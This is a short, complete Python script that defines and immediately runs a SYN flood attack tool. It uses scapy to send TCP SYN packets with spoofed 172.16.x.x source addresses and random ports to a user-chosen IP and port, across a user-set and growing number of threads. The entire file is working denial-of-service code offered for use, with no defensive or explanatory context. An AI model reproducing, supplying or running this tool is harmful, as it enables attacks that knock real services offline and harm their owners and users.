def SYN_flood():
    from os import geteuid
    if geteuid()!=0:
        print('Root privilege required')
        return
    from scapy.layers.inet import IP,TCP
    from scapy.sendrecv import send
    from threading import Thread,Event
    from time import sleep
    import random
    ip,port=input('Enter IP to flood: '), input('Enter port to flood: ')
    if not int(port) in range(1,65536):
        print('Invalid port entered')
        return
    port=int(port)
    stop_event=Event()

    thread_num=input('How many threads would you like to start with? ')
    if not thread_num.isdigit():
        print('Invalid input')
        return
    def atttack(stop_event,RHOST,RPORT):
        while not stop_event.is_set():
            LHOST='172.16.'+str(random.randint(1,254))+'.'+str(random.randint(1,254))
            LPORT= random.randint(1000,65535)
            ip_packet=IP(src=LHOST,dst=RHOST)
            sess_packet=TCP(sport=LPORT,dport=RPORT,flags='S')
            try:
                packet=ip_packet/sess_packet
                send(packet,verbose=0)
            except OSError:
                continue
            except Exception as e:
                print(f'Error encountered: {e}')
                continue
    def create_thread(num):
        curr_thread=[]
        for i in range(num):
            tn=Thread(target=atttack,args=(stop_event,ip,port))
            curr_thread.append(tn)
            tn.start()
        return curr_thread
    
    threads=[]
    threads.extend(create_thread(int(thread_num)))

    while True:
        sleep(2)
        print(f"Enter number of threads to add (there are {len(threads)} active threads currently) or enter n/N to quit: ")
        thread_num=input()
        if thread_num.lower()=='n':
            print('Exiting gracefully...')
            stop_event.set()
            for i in threads:
                i.join()
            print('All threads stopped, bye')
            break
        if thread_num.isdigit():
            threads.extend(create_thread(int(thread_num)))


SYN_flood()
